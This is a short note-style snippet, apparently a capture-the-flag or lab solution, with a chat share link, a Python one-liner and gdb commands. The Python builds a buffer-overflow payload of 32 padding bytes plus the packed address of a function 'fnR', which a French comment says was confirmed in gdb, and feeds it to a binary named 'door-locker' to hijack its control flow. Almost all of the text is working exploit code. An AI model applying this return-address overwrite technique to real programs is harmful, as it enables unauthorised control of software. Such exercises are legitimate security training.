https://chat.deepseek.com/share/n2iwsv3fpkquiny79m

python3 -c "
import sys
import struct

# Adresse de fnR confirmée par gdb
fnR_addr = 0x5655623b

payload = b'A' * 32 + struct.pack('<I', fnR_addr)
sys.stdout.buffer.write(payload)
" > final_exploit.bin

gdb ./door-locker
run test test < final_exploit.bin